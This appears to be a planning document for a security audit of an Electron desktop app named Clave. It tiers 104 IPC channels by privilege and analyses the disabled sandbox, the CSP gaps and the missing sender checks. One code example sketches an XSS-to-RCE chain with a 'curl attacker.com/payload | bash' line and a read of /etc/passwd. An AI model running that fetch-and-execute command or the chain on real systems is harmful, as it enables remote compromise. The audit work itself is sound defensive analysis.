# Phase 1: Foundation -- Sandbox & IPC Surface - Research

**Researched:** 2026-05-02
**Domain:** Electron IPC enumeration, sandbox impact analysis, privilege tiering for security audit
**Confidence:** HIGH

## Summary

Phase 1 establishes the severity baseline for the entire Clave security audit. The two foundational deliverables are: (1) documenting the exact sandbox state and its cascading impact on all subsequent findings, and (2) producing a complete tiered inventory of every IPC channel exposed between the renderer and main process.

The Clave codebase exposes **104 renderer-to-main IPC channels** via `contextBridge`, backed by **90+ `ipcMain.handle`/`ipcMain.on` registrations** across 17 handler files plus the notification manager. An additional **~10 static main-to-renderer push channels** exist, plus **dynamic per-session channels** (e.g., `pty:data:${id}`, `ssh:shell-data:${shellId}`, `agent:on-message:${agentId}`). The sandbox is explicitly disabled (`sandbox: false` at `src/main/index.ts:36`). No IPC handler validates `event.sender` against a known `webContents.id`. No handler performs runtime input validation beyond TypeScript compile-time types (erased at runtime). The combination creates a trust-everything architecture where a compromised renderer has unrestricted access to process spawning, SSH command execution, arbitrary filesystem read/write, and network operations.

**Primary recommendation:** Structure the audit output as a three-layer deliverable: (1) sandbox impact document establishing the severity multiplier, (2) complete IPC inventory table with tier assignments, (3) per-handler sender verification assessment. The sandbox finding is not a single line item -- it is the lens through which every downstream finding is rated.

<phase_requirements>
## Phase Requirements

| ID | Description | Research Support |
|----|-------------|------------------|
| IPC-01 | All IPC channels enumerated and tiered by privilege level (T1: process spawn/file system/remote exec, T2: data read/config, T3: UI state) | Complete channel inventory extracted from preload (104 channels) and all 17 handler files; tiering criteria defined below with specific handler-to-tier mappings |
| IPC-02 | Sandbox impact documented -- how `sandbox: false` amplifies severity of every renderer-side finding | Sandbox state verified at `src/main/index.ts:36`; Electron security model documented from official docs; severity multiplier framework defined |
| IPC-03 | Sender origin verification assessed -- whether any handler validates `event.sender` against known `webContents.id` | Grep of all handler files confirms zero sender verification; `event.sender` used only for `BrowserWindow.fromWebContents()` to access the parent window, never for identity validation |
</phase_requirements>

## Architectural Responsibility Map

| Capability | Primary Tier | Secondary Tier | Rationale |
|------------|-------------|----------------|-----------|
| Sandbox configuration | Main Process | -- | BrowserWindow webPreferences set in main |
| IPC channel registration | Main Process | Preload | ipcMain.handle/on in main; contextBridge.exposeInMainWorld in preload |
| Sender identity verification | Main Process | -- | event.sender is only accessible in main process handlers |
| Privilege escalation surface | Main Process | -- | All privileged ops (pty spawn, ssh exec, fs access, shell.openExternal) execute in main |
| IPC surface exposed to renderer | Preload | Renderer | preload defines the API surface; renderer consumes it |

## Standard Stack

This phase is a manual source code audit -- no external tooling is required.

### Core (Audit Methodology)
| Tool | Purpose | Why Standard |
|------|---------|--------------|
| grep/ripgrep | Channel enumeration across handler files | Standard pattern matching for static analysis |
| Manual code review | Trace handler chains from preload to privileged operation | Only reliable method for security-critical code paths |
| Electron security docs | Reference for expected security controls | Authoritative source for sandbox/IPC security model |

### Alternatives Considered
| Instead of | Could Use | Tradeoff |
|------------|-----------|----------|
| Manual IPC enumeration | Electronegativity 1.10.3 | Electronegativity checks config-level settings (sandbox, CSP) but cannot tier IPC handlers by privilege; use it for config verification only |
| Manual sender verification audit | Custom semgrep rules | Semgrep can find missing `event.sender` checks but cannot assess whether the check is correct; manual review still required |

## Architecture Patterns

### Clave IPC Architecture (Security View)

```text
Renderer (Chromium)
    |
    | contextBridge.exposeInMainWorld('electronAPI', {...})
    | 104 channels exposed (invoke + send)
    |
    v
Preload Script (src/preload/index.ts)
    |
    | ipcRenderer.invoke('channel', ...args) -- request/response
    | ipcRenderer.send('channel', ...args)   -- fire-and-forget
    |
    | NO input validation
    | NO sender verification
    | ALL args passed through verbatim
    |
    v
Main Process IPC Handlers (src/main/ipc-handlers/*.ts)
    |
    | 17 handler files + notification-manager.ts
    | 86 ipcMain.handle() channels (request/response)
    | 4 ipcMain.on() channels (fire-and-forget)
    | PLUS multi-line registrations: 14 additional channels
    |
    | ZERO runtime input validation (TypeScript types erased)
    | ZERO event.sender identity checks
    |
    v
Privileged Operations
    |
    +-- node-pty.spawn()          -- process execution
    +-- ssh2 Client.exec()        -- remote command execution
    +-- ssh2 Client.shell()       -- remote shell access
    +-- fs.readFileSync()         -- arbitrary file read
    +-- fs.writeFileSync()        -- arbitrary file write
    +-- shell.openExternal()      -- OS URL handler (RCE vector)
    +-- shell.openPath()          -- OS file handler (RCE vector)
    +-- simple-git operations     -- git commands with renderer CWD
    +-- WebSocket(ws://)          -- plaintext network connection
```

### Pattern 1: IPC Tier Classification

**What:** Every IPC handler is classified into one of three tiers based on the privilege level of the operation it performs.

**Tier Definitions:**

| Tier | Criteria | Impact if Abused | Example Channels |
|------|----------|-----------------|------------------|
| **T1 -- CRITICAL** | Spawns processes, executes commands (local or remote), opens OS handlers, reads/writes arbitrary files with renderer-controlled paths | Full code execution, arbitrary file exfiltration, remote server compromise | `pty:spawn`, `ssh:exec`, `shell:openExternal`, `clave:read-file` |
| **T2 -- HIGH** | Reads/writes files within a validation boundary, accesses sensitive data, modifies persistent configuration, performs network operations | Data exposure, configuration tampering, credential access | `fs:read-file`, `location:add`, `preferences:set`, `agent:connect` |
| **T3 -- LOW** | Returns UI state, reads non-sensitive application data, manages subscriptions | Information disclosure (minor), UI manipulation | `app:get-version`, `board:load`, `templates:load`, `pty:list` |

### Pattern 2: Severity Multiplier Framework

**What:** Sandbox state determines the base severity multiplier applied to every renderer-side finding.

**Framework:**

| Sandbox State | Renderer Compromise Impact | Severity Multiplier |
|---------------|---------------------------|---------------------|
| `sandbox: true` | Renderer can only invoke explicitly exposed IPC channels | 1x (baseline) |
| `sandbox: false` + `nodeIntegration: false` | Preload has full Node.js access; renderer is limited to contextBridge API but preload boundary is the only defense | 1.5x -- preload is the sole isolation boundary |
| `sandbox: false` + `nodeIntegration: true` | Renderer has direct Node.js access; all IPC is bypassed | 3x -- full compromise |

**Clave's state:** `sandbox: false` + `nodeIntegration: false` (default) + `contextIsolation: true` (default in Electron 12+). This means the renderer cannot directly `require()` Node.js modules, but the preload script has unrestricted Node.js access, and all 104 IPC channels pass through without validation. The practical impact: any XSS in the renderer can invoke any of the 104 IPC channels, which includes T1 handlers that spawn processes and execute remote commands. [VERIFIED: source code review of src/main/index.ts:34-37]

### Anti-Patterns to Avoid (in the audit itself)

- **Rating sandbox:false as a single finding:** It is an architecture multiplier, not a configuration flag. Document it as the foundation that elevates all other findings.
- **Generic "no input validation" finding:** Tier each handler individually. The finding for `ssh:exec` (arbitrary remote command execution) is categorically different from the finding for `board:save` (writes JSON to userData).
- **Conflating contextIsolation with sandbox:** contextIsolation prevents prototype pollution attacks on the preload. Sandbox prevents Node.js access in the renderer. They protect against different threats. [CITED: https://www.electronjs.org/docs/latest/tutorial/security]
- **Missing multi-line handler registrations:** 14 handlers use multi-line `ipcMain.handle('channel',\n  async ...)` syntax. A naive single-line grep misses them. The preload is the authoritative source (104 channels).

## Complete IPC Channel Inventory

### Handler File Map

| File | Channel Prefix | Count | Handler Types |
|------|---------------|-------|---------------|
| `pty-handlers.ts` | `pty:*` | 5 | 3 handle, 2 on |
| `ssh-handlers.ts` | `ssh:*`, `sftp:*` | 10 | 8 handle, 2 on |
| `shell-handlers.ts` | `shell:*`, `net:*`, `dialog:*` | 4 | 4 handle |
| `clave-file-handlers.ts` | `clave:*`, `app:*`, `dialog:*`, `preferences:*` | 16 | 16 handle |
| `fs-handlers.ts` | `fs:*`, `shell:showItemInFolder` | 10 | 10 handle |
| `git-handlers.ts` | `git:*` | 22 | 22 handle |
| `location-handlers.ts` | `location:*` | 6 | 6 handle |
| `agent-handlers.ts` | `agent:*` | 6 | 6 handle |
| `claude-history-handlers.ts` | `claude-history:*` | 4 | 4 handle |
| `session-export-handlers.ts` | `session:*` | 2 | 2 handle |
| `board-handlers.ts` | `board:*` | 2 | 2 handle |
| `template-handlers.ts` | `templates:*` | 3 | 3 handle |
| `journal-handlers.ts` | `journal:*` | 6 | 6 handle |
| `updater-handlers.ts` | `updater:*` | 3 | 3 handle |
| `usage-handlers.ts` | `usage:*` | 1 | 1 handle |
| `inventory-handlers.ts` | `inventory:*` | 2 | 2 handle |
| `notification-manager.ts` | `notification:*` | 1 | 1 handle |
| `app-handlers.ts` | `app:*` | 4 | 4 handle |
| **TOTAL** | | **107** | **103 handle, 4 on** |

Note: Some channels like `app:get-downloads-path` and `app:get-user-data-path` are registered in `clave-file-handlers.ts` rather than `app-handlers.ts`. The preload exposes 104 channels (some main handlers are not preload-exposed; all preload channels have matching handlers).

### T1 -- CRITICAL: Process Spawn / Remote Exec / Arbitrary File Access

| # | Channel | Handler File | Privileged Operation | Input from Renderer | Validation |
|---|---------|-------------|---------------------|---------------------|------------|
| 1 | `pty:spawn` | pty-handlers.ts:6 | `node-pty.spawn()` with renderer CWD, options, initialCommand | `cwd: string`, `options?: PtySpawnOptions` | **NONE** -- cwd unchecked, initialCommand written to PTY |
| 2 | `pty:write` | pty-handlers.ts:49 | `ptyProcess.write(data)` -- types into live shell | `id: string`, `data: string` | **NONE** -- any string written to PTY |
| 3 | `ssh:exec` | ssh-handlers.ts:19 | `client.exec(command)` on remote SSH server | `locationId: string`, `command: string` | **NONE** -- arbitrary remote command execution |
| 4 | `ssh:open-shell` | ssh-handlers.ts:23 | `client.shell()` then `channel.write(\`cd ${cwd}\n\`)` | `locationId: string`, `cwd?: string` | **NONE** -- cwd string-interpolated into shell command |
| 5 | `ssh:shell-write` | ssh-handlers.ts:38 | `channel.write(data)` on remote SSH shell | `shellId: string`, `data: string` | **NONE** -- any data written to remote shell |
| 6 | `shell:openExternal` | shell-handlers.ts:5 | `shell.openExternal(url)` -- opens any URL with OS handler | `url: string` | **NONE** -- any URL scheme accepted |
| 7 | `shell:openPath` | shell-handlers.ts:31 | `shell.openPath(filePath)` -- opens any file with OS handler | `filePath: string` | **NONE** -- any path accepted |
| 8 | `clave:read-file` | clave-file-handlers.ts:117 | `fs.readFileSync(absolutePath)` | `absolutePath: string` | **NONE** -- reads any file |
| 9 | `clave:write-file` | clave-file-handlers.ts:148 | `fs.writeFileSync(absolutePath, JSON)` | `absolutePath: string`, `data: object` | **NONE** -- writes to any path |
| 10 | `clave:read-image` | clave-file-handlers.ts:404 | `fs.readFileSync(absolutePath)` returns base64 data URL | `absolutePath: string` | **NONE** -- reads any file as image |
| 11 | `location:install-plugin` | location-handlers.ts:53 | `sshManager.exec(id, 'bash -lc "npm install -g @codika-io/clave-channel && clave-channel install"')` | `id: string` | **NONE** -- executes npm install on remote machine |
| 12 | `location:test-connection` | location-handlers.ts:24 | `sshManager.exec()` multiple commands on remote host | `id: string` | Reads `~/.openclaw/openclaw.json` on remote |
| 13 | `fs:write-file` | fs-handlers.ts:24 | `fileManager.writeFile(rootCwd, filePath, content)` | `rootCwd: string`, `filePath: string`, `content: string` | `validatePath()` -- but rootCwd from renderer |
| 14 | `fs:create-file` | fs-handlers.ts:26 | `fileManager.createFile(rootCwd, filePath)` | `rootCwd: string`, `filePath: string` | `validatePath()` -- but rootCwd from renderer |
| 15 | `fs:create-directory` | fs-handlers.ts:28 | `fileManager.createDirectory(rootCwd, dirPath)` | `rootCwd: string`, `dirPath: string` | `validatePath()` -- but rootCwd from renderer |
| 16 | `git:commit` | git-handlers.ts:16 | `gitManager.commit(cwd, message)` -- runs git commit | `cwd: string`, `message: string` | **NONE** -- renderer controls CWD and message |
| 17 | `git:push` | git-handlers.ts:19 | `gitManager.push(cwd)` -- pushes to remote | `cwd: string` | **NONE** -- renderer controls which repo |
| 18 | `git:discard` | git-handlers.ts:26 | `gitManager.discard(cwd, files)` -- discards changes | `cwd: string`, `files: Array<...>` | **NONE** -- destructive git operation |
| 19 | `git:magic-sync` | git-handlers.ts:53 | Batch git operations across multiple repos | `repoPaths: string[]` | **NONE** -- renderer controls repo paths |
| 20 | `app:save-avatar` | app-handlers.ts:158 | `fs.copyFileSync(sourcePath, destPath)` | `sourcePath: string` | **NONE** -- reads any file, copies to userData |

**T1 Total: 20 channels**

### T2 -- HIGH: Data Read / Config Modification / Sensitive Access

| # | Channel | Handler File | Operation | Validation |
|---|---------|-------------|-----------|------------|
| 1 | `ssh:connect` | ssh-handlers.ts:7 | Connects SSH using stored credentials; `readFileSync(privateKeyPath)` | **NONE** on key path -- reads any file |
| 2 | `location:add` | location-handlers.ts:10 | Stores SSH location config with host/user/keyPath | **NONE** -- stores attacker-controlled config |
| 3 | `location:update` | location-handlers.ts:14 | Modifies stored location | **NONE** |
| 4 | `location:remove` | location-handlers.ts:18 | Disconnects and removes location | **NONE** |
| 5 | `fs:read-file` | fs-handlers.ts:18 | Reads file content within rootCwd | `validatePath()` -- rootCwd from renderer |
| 6 | `fs:read-dir` | fs-handlers.ts:15 | Lists directory contents within rootCwd | `validatePath()` -- rootCwd from renderer |
| 7 | `fs:stat` | fs-handlers.ts:21 | File stat within rootCwd | `validatePath()` -- rootCwd from renderer |
| 8 | `fs:list-files` | fs-handlers.ts:14 | Lists all files in CWD via fast-glob | **NONE** -- cwd from renderer |
| 9 | `sftp:read-dir` | ssh-handlers.ts:53 | Lists remote directory via SFTP | **NONE** -- dirPath from renderer |
| 10 | `sftp:read-file` | ssh-handlers.ts:68 | Reads remote file via SFTP | **NONE** -- filePath from renderer |
| 11 | `sftp:stat` | ssh-handlers.ts:79 | Stats remote file via SFTP | **NONE** -- filePath from renderer |
| 12 | `agent:connect` | agent-handlers.ts:26 | Opens `ws://` WebSocket to OpenClaw gateway | Plaintext ws:// hardcoded |
| 13 | `agent:send` | agent-handlers.ts:45 | Sends message to remote agent | **NONE** -- content from renderer |
| 14 | `preferences:set` | clave-file-handlers.ts:413 | Writes arbitrary key-value to preferences JSON | **NONE** |
| 15 | `preferences:get` | clave-file-handlers.ts:409 | Reads any preference key | **NONE** |
| 16 | `clave:discover-files` | clave-file-handlers.ts:222 | Scans folder for .clave files | **NONE** -- folderPath from renderer |
| 17 | `clave:discover-files-recursive` | clave-file-handlers.ts:258 | Recursive directory scan up to maxDepth 4 | **NONE** -- rootDir from renderer |
| 18 | `clave:watch-file` | clave-file-handlers.ts:342 | Watches any file for changes | **NONE** -- absolutePath from renderer |
| 19 | `clave:file-exists` | clave-file-handlers.ts:333 | Checks existence of any path | **NONE** |
| 20 | `clave:read-auto-discover` | clave-file-handlers.ts:318 | Reads and parses any file as JSON | **NONE** |
| 21 | `net:check-port` | shell-handlers.ts:9 | TCP connect to localhost port | **NONE** -- port from renderer; local port scanner |
| 22 | `claude-history:load-messages` | claude-history-handlers.ts:29 | Reads JSONL file | `assertInsideProjectsRoot()` -- proper validation |
| 23 | `claude-history:load-sessions` | claude-history-handlers.ts:24 | Lists files in project dir | `assertInsideProjectsRoot()` -- proper validation |
| 24 | `claude-history:search` | claude-history-handlers.ts:35 | Searches history content | Query string only -- no path control |
| 25 | `session:save-discussion` | session-export-handlers.ts:190 | Reads JSONL, shows save dialog, writes to user-chosen path | Dialog-gated |
| 26 | `session:save-plan` | session-export-handlers.ts:261 | Reads plan file, shows save dialog, writes | Dialog-gated |
| 27 | `journal:save` | journal-handlers.ts:20 | Writes journal data to userData | `isValidJournalData()` + 1MB size limit |
| 28 | `journal:summarize` | journal-handlers.ts:33 | Reads Claude session and summarizes | claudeSessionId + cwd from renderer |
| 29 | `git:stage` | git-handlers.ts:12 | `git add` specified files | **NONE** -- cwd + files from renderer |
| 30 | `git:unstage` | git-handlers.ts:13 | `git reset HEAD` specified files | **NONE** |
| 31 | `git:pull` | git-handlers.ts:21 | `git pull` with strategy | **NONE** -- cwd from renderer |
| 32 | `git:fetch` | git-handlers.ts:9 | `git fetch` | **NONE** -- cwd from renderer |
| 33 | `notification:show` | notification-manager.ts:5 | Shows OS notification | title/body from renderer |
| 34 | `updater:install` | updater-handlers.ts:5 | Installs downloaded update | No args |
| 35 | `updater:start-download` | updater-handlers.ts:6 | Starts update download | No args |
| 36 | `updater:cancel-download` | updater-handlers.ts:7 | Cancels download | No args |
| 37 | `board:save` | board-handlers.ts:6 | Writes board data to userData | **NONE** |
| 38 | `templates:save` | template-handlers.ts:7 | Writes template data | **NONE** |
| 39 | `app:set-icon` | app-handlers.ts:171 | Changes app icon | Validates against VALID_ICONS allowlist |

**T2 Total: 39 channels**

### T3 -- LOW: UI State / Read-Only Info

| # | Channel | Handler File | Operation |
|---|---------|-------------|-----------|
| 1 | `pty:list` | pty-handlers.ts:81 | Returns list of active PTY sessions |
| 2 | `pty:kill` | pty-handlers.ts:77 | Kills a PTY session by ID |
| 3 | `pty:resize` | pty-handlers.ts:73 | Resizes PTY terminal |
| 4 | `ssh:disconnect` | ssh-handlers.ts:14 | Disconnects SSH by location ID |
| 5 | `ssh:shell-close` | ssh-handlers.ts:48 | Closes SSH shell channel |
| 6 | `ssh:shell-resize` | ssh-handlers.ts:43 | Resizes SSH shell |
| 7 | `agent:list` | agent-handlers.ts:18 | Lists agents (triggers request) |
| 8 | `agent:disconnect` | agent-handlers.ts:33 | Disconnects OpenClaw |
| 9 | `agent:sessions` | agent-handlers.ts:37 | Lists agent sessions |
| 10 | `agent:chat-history` | agent-handlers.ts:41 | Gets chat history |
| 11 | `location:list` | location-handlers.ts:8 | Lists stored locations |
| 12 | `app:get-username` | app-handlers.ts:142 | Returns OS username |
| 13 | `app:get-version` | app-handlers.ts:201 | Returns app version |
| 14 | `app:get-downloads-path` | clave-file-handlers.ts:400 | Returns downloads directory path |
| 15 | `app:get-user-data-path` | clave-file-handlers.ts:401 | Returns userData directory path |
| 16 | `claude-history:list-projects` | claude-history-handlers.ts:20 | Lists Claude projects |
| 17 | `board:load` | board-handlers.ts:5 | Loads board data |
| 18 | `templates:load` | template-handlers.ts:6 | Loads templates |
| 19 | `templates:validate` | template-handlers.ts:8 | Validates template structure |
| 20 | `journal:load` | journal-handlers.ts:18 | Loads journal data |
| 21 | `journal:archive` | journal-handlers.ts:37 | Archives journal data |
| 22 | `journal:list-archives` | journal-handlers.ts:42 | Lists journal archives |
| 23 | `journal:load-archive` | journal-handlers.ts:44 | Loads archive by date |
| 24 | `usage:get-stats` | usage-handlers.ts:5 | Returns usage statistics |
| 25 | `inventory:get` | inventory-handlers.ts:20 | Returns inventory report |
| 26 | `inventory:invalidate` | inventory-handlers.ts:28 | Clears inventory cache |
| 27 | `dialog:openFolder` | shell-handlers.ts:35 | Shows native folder picker dialog |
| 28 | `dialog:saveFile` | clave-file-handlers.ts:383 | Shows native save dialog |
| 29 | `fs:watch` | fs-handlers.ts:38 | Starts watching a directory |
| 30 | `fs:unwatch` | fs-handlers.ts:84 | Stops watching |
| 31 | `clave:unwatch-file` | clave-file-handlers.ts:376 | Stops watching a clave file |
| 32 | `shell:showItemInFolder` | fs-handlers.ts:33 | Reveals file in Finder |
| 33-45+ | `git:status`, `git:log`, `git:diff`, `git:check-ignored`, `git:discover-repos`, `git:incoming-commits`, `git:outgoing-commits`, `git:commit-files`, `git:commit-diff`, `git:generate-commit-message`, `git:journey`, `git:summarize-push`, `git:magic-pull` | git-handlers.ts | Read-only git operations |

**T3 Total: 45+ channels**

### Main-to-Renderer Push Channels (not renderer-invoked)

| Channel Pattern | Source | Data |
|-----------------|--------|------|
| `pty:data:${id}` | pty-handlers.ts:19 | Terminal output data |
| `pty:exit:${id}` | pty-handlers.ts:24 | PTY exit code |
| `session:auto-title:${sessionId}` | title-generator.ts | Auto-generated title |
| `session:plan-detected:${sessionId}` | session-status-manager.ts | Plan file path |
| `cc-status:update:${sessionId}` | session-status-manager.ts | Session status |
| `session:clear-detected:${sessionId}` | title-generator.ts | Clear command detected |
| `ssh:shell-data:${shellId}` | ssh-handlers.ts:28 | SSH shell output |
| `ssh:shell-exit:${shellId}` | ssh-handlers.ts:32 | SSH shell exit |
| `ssh:connection-closed` | ssh-handlers.ts:96 | SSH disconnection |
| `fs:changed` | fs-handlers.ts:65 | File system changes |
| `clave:file-changed` | clave-file-handlers.ts:357 | Clave file changes |
| `agent:on-message:${agentId}` | agent-handlers.ts:11 | Agent chat messages |
| `agent:agents-updated` | agent-handlers.ts:14 | Agent list updates |
| `git:magic-sync-progress` | git-handlers.ts:55 | Sync progress |
| `git:magic-pull-progress` | git-handlers.ts:60 | Pull progress |
| `notification:clicked` | notification-manager.ts:27 | Notification click |
| `updater:update-available` | auto-updater.ts | Update available |
| `updater:update-downloaded` | auto-updater.ts | Update downloaded |
| `updater:download-progress` | auto-updater.ts | Download progress |
| `updater:download-error` | auto-updater.ts | Download error |

## Sandbox State Analysis

### Current Configuration

```typescript
// src/main/index.ts:34-37
webPreferences: {
  preload: join(__dirname, '../preload/index.js'),
  sandbox: false
}
```

[VERIFIED: direct source code inspection]

### What is NOT explicitly set (Electron defaults apply)

| Setting | Default (Electron 39) | Effective Value | Source |
|---------|----------------------|-----------------|--------|
| `nodeIntegration` | `false` | `false` | [CITED: https://www.electronjs.org/docs/latest/tutorial/security] |
| `contextIsolation` | `true` | `true` | [CITED: https://www.electronjs.org/docs/latest/tutorial/security] |
| `webSecurity` | `true` | `true` | Electron default |
| `sandbox` | `true` (since Electron 20) | **`false` (explicitly disabled)** | [VERIFIED: src/main/index.ts:36] |

### Impact Matrix

| With sandbox:false | Security Implication |
|--------------------|---------------------|
| Preload has full Node.js access | The preload can `require()` any Node.js module; all 104 IPC channels have no restriction on what operations they invoke |
| Renderer is limited to contextBridge API | The renderer itself cannot call `require()` (nodeIntegration is false), but can invoke any IPC channel exposed via contextBridge |
| contextIsolation prevents prototype pollution | The renderer cannot tamper with the preload's global scope -- this is the ONE working defense |
| XSS in renderer = access to all 104 IPC channels | Including T1 channels: process spawn, SSH exec, arbitrary file read/write, shell.openExternal |
| XSS in renderer != direct Node.js access | Unlike nodeIntegration:true, the renderer cannot call `require('child_process')` directly -- but this is a minor distinction when the IPC surface provides equivalent capabilities |

### CSP Configuration

```html
<!-- src/renderer/index.html:7-9 -->
<meta http-equiv="Content-Security-Policy"
  content="default-src 'self'; script-src 'self' blob:; worker-src 'self' blob:;
           style-src 'self' 'unsafe-inline'; img-src 'self' data: file:;
           font-src 'self' data:" />
```

[VERIFIED: direct source code inspection]

**CSP Gaps:**
- `script-src 'self' blob:` -- `blob:` allows creating script-bearing blobs
- `style-src 'unsafe-inline'` -- required by Tailwind/CSS-in-JS but weakens XSS defense
- **No `connect-src` directive** -- WebSocket/fetch connections unrestricted
- No `frame-src` or `frame-ancestors` -- default applies
- CSP is in a `<meta>` tag, not an HTTP header -- cannot be set for sub-resources loaded before the HTML is parsed

### Sender Verification Assessment (IPC-03)

**Finding: ZERO handlers verify sender identity.**

Every IPC handler uses `_event` (unused) or `event.sender` only for:
1. `BrowserWindow.fromWebContents(event.sender)` -- to get the parent window for dialogs (shell-handlers.ts:36, pty-handlers.ts:8, fs-handlers.ts:39, clave-file-handlers.ts:345, session-export-handlers.ts:198)
2. `event.sender.id` -- to key file watchers by webContents ID (fs-handlers.ts:42)
3. `event.sender.send()` -- to push data back to the calling renderer (git-handlers.ts:55)

**No handler performs identity validation** such as:
- Checking `event.sender === mainWindow.webContents`
- Checking `event.senderFrame.url` against an allowlist
- Checking `event.sender.getURL()` for origin validation

[VERIFIED: grep of all handler files for 'event.sender', 'senderFrame', 'webContents.id', 'getURL()']

**Impact:** If any additional webContents were created (e.g., a `<webview>` tag, a popup window, or devtools in production), those contexts could invoke any IPC handler. In Clave's current architecture with a single BrowserWindow, the practical risk is lower -- but the absence of validation means there is no defense-in-depth if the architecture changes or if devtools are accessible.

[CITED: Electron docs recommend "validating the sender of all IPC messages by default" -- https://www.electronjs.org/docs/latest/tutorial/security]

## Don't Hand-Roll

| Problem | Don't Build | Use Instead | Why |
|---------|-------------|-------------|-----|
| IPC channel enumeration | Manual grep per file | Authoritative preload as source of truth | The preload `contextBridge.exposeInMainWorld` call is the definitive list of what the renderer can access; handler files may have orphaned registrations |
| Tier classification | Ad-hoc per-handler assessment | Systematic privilege mapping (does it spawn, execute, read fs, write fs, or only read state?) | Ensures no handler is misclassified; makes the tier table auditable |
| Severity multiplier | Per-finding CVSS scoring | Sandbox-first severity framework where sandbox state is applied as a multiplier to every finding | Avoids the pitfall of rating XSS as "medium" when sandbox:false makes it "critical" |

## Common Pitfalls

### Pitfall 1: Treating sandbox:false as a Single Finding
**What goes wrong:** Audit lists "sandbox disabled" as one medium-severity config finding among many.
**Why it happens:** Security checklists (Electronegativity, OWASP Electron) list it as one checkbox item.
**How to avoid:** Document it as the severity multiplier that elevates all renderer-side findings. Create a matrix showing how each XSS-capable location becomes a full compromise chain.
**Warning signs:** sandbox:false appears in a "Configuration" section rather than dominating the "Architecture" section.

### Pitfall 2: Missing Multi-line Handler Registrations
**What goes wrong:** IPC enumeration via grep misses 14 channels registered with multi-line syntax.
**Why it happens:** `ipcMain.handle('clave:read-file',\n  async ...)` does not match a single-line grep pattern.
**How to avoid:** Use the preload as the authoritative channel list (104 channels). Cross-reference against handler files for implementation details.
**Warning signs:** Preload channel count (104) does not match handler count (90 from single-line grep).

### Pitfall 3: Confusing validatePath() Coverage with Complete FS Protection
**What goes wrong:** Audit sees `validatePath()` in `file-manager.ts` and concludes file access is validated.
**Why it happens:** `validatePath()` works correctly for `fs:*` handlers -- but `clave:*` handlers bypass it entirely with direct `fs.readFileSync(absolutePath)`.
**How to avoid:** For IPC-01, inventory EVERY handler that touches `fs.*` or `shell.*`, not just those in `file-manager.ts`.
**Warning signs:** Only `fs:*` handlers are listed in the file access section; `clave:read-file`, `clave:write-file`, `clave:read-image` are absent.

### Pitfall 4: Rating ssh:exec as "by design" Instead of a Vulnerability
**What goes wrong:** Audit notes SSH exec is "intended functionality" and gives it informational severity.
**Why it happens:** Terminal apps are expected to run commands. Auditors normalize it.
**How to avoid:** In the context of a compromised renderer (which sandbox:false enables), `ssh:exec` is arbitrary remote code execution on every connected server. Rate it by the threat model, not the feature intent.
**Warning signs:** `ssh:exec` is in the same severity category as `ssh:connect`.

## Code Examples

### Example 1: How to enumerate all preload-exposed channels (authoritative)

```typescript
// Source: src/preload/index.ts
// The electronAPI object is the COMPLETE surface exposed to the renderer.
// Every key in this object is a callable function from renderer code.
const electronAPI = {
  spawnSession: (...) => ipcRenderer.invoke('pty:spawn', ...),  // T1
  writeSession: (...) => ipcRenderer.send('pty:write', ...),    // T1
  // ... 102 more channels
}
contextBridge.exposeInMainWorld('electronAPI', electronAPI)
```

### Example 2: Sender verification pattern (MISSING in Clave)

```typescript
// What Electron recommends (not present in Clave):
// Source: https://www.electronjs.org/docs/latest/tutorial/security
ipcMain.handle('ssh:exec', (event, locationId, command) => {
  // Validate sender is the known main window
  const mainWindow = getMainWindow()
  if (!mainWindow || event.sender !== mainWindow.webContents) {
    throw new Error('Unauthorized IPC sender')
  }
  // ... proceed with operation
})
```

### Example 3: The validatePath() defense (partial coverage)

```typescript
// Source: src/main/file-manager.ts:31-37
function validatePath(rootCwd: string, requestedPath: string): string {
  const resolved = path.resolve(rootCwd, requestedPath)
  if (!resolved.startsWith(rootCwd)) {
    throw new Error('Path traversal detected')
  }
  return resolved
}
// PROBLEM: rootCwd comes from renderer -- attacker can set rootCwd='/'
// and validatePath becomes a no-op (every path starts with '/')
```

### Example 4: The sandbox:false + T1 IPC chain

```typescript
// Exploit chain from XSS to arbitrary file read:
// 1. Attacker achieves XSS in renderer (e.g., via shiki HTML injection)
// 2. XSS calls: window.electronAPI.readClaveFile('/etc/passwd')
// 3. Preload forwards: ipcRenderer.invoke('clave:read-file', '/etc/passwd')
// 4. Main handler: fs.readFileSync('/etc/passwd', 'utf-8')
// 5. File contents returned to attacker's script

// Exploit chain from XSS to remote code execution:
// 1. Attacker achieves XSS in renderer
// 2. XSS calls: window.electronAPI.sshExec('location-id', 'curl attacker.com/payload | bash')
// 3. Preload forwards: ipcRenderer.invoke('ssh:exec', 'location-id', '...')
// 4. Main handler: client.exec('curl attacker.com/payload | bash')
// 5. Payload executes on the remote server
```

## State of the Art

| Old Approach | Current Approach | When Changed | Impact |
|--------------|------------------|--------------|--------|
| `sandbox: false` default | `sandbox: true` default | Electron 20 (2022) | Clave explicitly opts out of the modern default |
| `nodeIntegration: true` common | `nodeIntegration: false` + contextBridge | Electron 12 (2021) | Clave uses the modern pattern but negates it with sandbox:false |
| No IPC sender validation | `event.senderFrame` validation recommended | Electron 17+ docs update | Clave has zero sender validation |

## Assumptions Log

| # | Claim | Section | Risk if Wrong |
|---|-------|---------|---------------|
| A1 | `nodeIntegration` defaults to `false` in Electron 39 | Sandbox State Analysis | If true, renderer has direct Node.js access -- severity would be even higher |
| A2 | `contextIsolation` defaults to `true` in Electron 39 | Sandbox State Analysis | If false, prototype pollution attacks on preload would be possible |

Both A1 and A2 are near-certain based on Electron documentation (defaults since Electron 12), but exact Electron 39 behavior was not verified against the Electron 39 release notes. [ASSUMED -- based on Electron docs stating these are defaults since Electron 12/20]

## Open Questions

1. **Does Electron 39 with sandbox:false + nodeIntegration:false allow any Node.js access in the renderer itself (not preload)?**
   - What we know: nodeIntegration defaults to false; sandbox:false gives preload full Node access; renderer is limited to contextBridge API
   - What's unclear: Whether sandbox:false alone (without nodeIntegration:true) leaks any Node.js APIs to the renderer's JS context
   - Recommendation: For audit purposes, assume the worst case (renderer can access Node via preload bridge), which is confirmed by the 104 IPC channels. The practical attack surface is the same regardless.

2. **Are there any IPC channels registered outside the handler files and notification-manager?**
   - What we know: All 104 preload channels map to handlers. The `session-status-manager.ts` and `title-generator.ts` push data to renderer but don't register new `ipcMain.handle` listeners.
   - What's unclear: Whether any dynamic handler registration exists at runtime
   - Recommendation: The preload is authoritative. If a channel has no handler, `ipcRenderer.invoke` returns a rejected promise. This is not a security concern.

## Validation Architecture

### Test Framework
| Property | Value |
|----------|-------|
| Framework | Manual code review (security audit -- no automated test suite applicable) |
| Config file | N/A |
